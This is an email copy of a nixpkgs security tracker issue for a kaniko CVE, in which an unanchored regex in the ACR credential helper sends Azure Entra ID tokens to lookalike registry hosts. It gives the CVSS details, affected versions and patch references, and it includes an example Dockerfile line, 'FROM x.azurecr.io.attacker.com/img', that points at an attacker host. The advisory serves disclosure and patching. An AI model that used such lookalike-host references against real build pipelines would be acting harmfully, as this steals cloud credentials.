From: "nixpkgs-security-tracker" <nixpkgs-security-tracker@users.noreply.github.com>
To: nixpkgs@nixlore.dev
Subject: kaniko can send the build's Azure (Entra ID) access token to lookalike ACR registry hosts
Date: Wed, 04 Nov 2026 08:09:31 +0000
Message-ID: <583050@nixpkgs.nixlore.dev>
List-Id: <nixpkgs.nixlore.dev>
X-GitHub-URL: https://github.com/NixOS/nixpkgs/issues/583050
X-GitHub-Login: nixpkgs-security-tracker
MIME-Version: 1.0
Content-Type: text/plain; charset=UTF-8
Content-Transfer-Encoding: 8bit

[Nixpkgs security tracker issue](https://tracker.security.nixos.org/issues/NIXPKGS-2026-3302)

## [CVE-2026-105769](https://tracker.security.nixos.org/suggestions/by-id/64970) ([NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-105769))

**9.3 CRITICAL** | CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N
- CVSS version (CVSS): 3.1
- Attack Vector (AV): Network (N)
- Attack Complexity (AC): Low (L)
- Privileges Required (PR): None (N)
- User Interaction (UI): Required (R)
- Scope (S): Changed (C)
- Confidentiality (C): High (H)
- Integrity (I): High (H)
- Availability (A): None (N)
- Modified Attack Vector (MAV): Network (N)
- Modified Attack Complexity (MAC): Low (L)
- Modified Privileges Required (MPR): None (N)
- Modified User Interaction (MUI): Required (R)
- Modified Confidentiality (MC): High (H)
- Modified Scope (MS): Changed (C)
- Modified Integrity (MI): High (H)
- Modified Availability (MA): None (N)

**kaniko can send the build's Azure (Entra ID) access token to lookalike ACR registry hosts**
kaniko before 1.25.20 can send a Microsoft Entra ID (Azure AD) access token for Azure Resource Manager to an attacker-controlled registry host. kaniko uses the Azure Container Registry credential helper github.com/chrismellard/docker-credential-acr-env, which decides whether a host is an ACR registry with an unanchored regular expression, so any hostname containing .azurecr.io, .azurecr.cn, .azurecr.de or .azurecr.us is accepted. kaniko consults this helper for any registry that has no credentials in the Docker config and is not a Google or Amazon ECR registry, before contacting the registry. A Dockerfile that references an image on a lookalike host, such as FROM x.azurecr.io.attacker.com/img or COPY --from=<image>, causes the helper to obtain a token from the build's Azure identity (service principal environment variables, federated workload identity token, or managed identity) and POST it to https://<host>/oauth2/exchange. The attacker can use the token against Azure Resource Manager with the identity's role assignments until it expires, and can exchange it for credentials to any ACR registry the identity can access. No RUN instruction or push is required. This issue is fixed in 1.25.20.

### References

- [GHSA-5q7h-w9jf-cx97](https://github.com/chainguard-forks/kaniko/security/advisories/GHSA-5q7h-w9jf-cx97) (`vendor-advisory`)
- https://github.com/chainguard-forks/kaniko/pull/495 (`patch`)
- https://github.com/chainguard-forks/kaniko/releases/tag/v1.25.20 (`release-notes`)
- https://github.com/chrismellard/docker-credential-acr-env/issues/21 (`issue-tracking`)
- [GO-2026-6225](https://pkg.go.dev/vuln/GO-2026-6225) (`third-party-advisory`)

## Affected packages

- `kaniko` ([pull requests](https://github.com/NixOS/nixpkgs/pulls?q=sort%3Aupdated-desc+is%3Apr+kaniko+in%3Atitle+-%3E+in%3Atitle))
  - 1.25.15@master
  - 1.25.15@release-26.05

## Affected package maintainers

@06kellyjac, @qjoly

# Next steps

- Start here if this is your first security issue: [Triaging and fixing security issues](https://github.com/NixOS/nixpkgs/blob/master/pkgs/README.md#triaging-and-fixing)
- Backports are usually needed: [Backporting security fixes](https://github.com/NixOS/nixpkgs/blob/master/CONTRIBUTING.md#how-to-backport-pull-requests)

---
GitHub: https://github.com/NixOS/nixpkgs/issues/583050
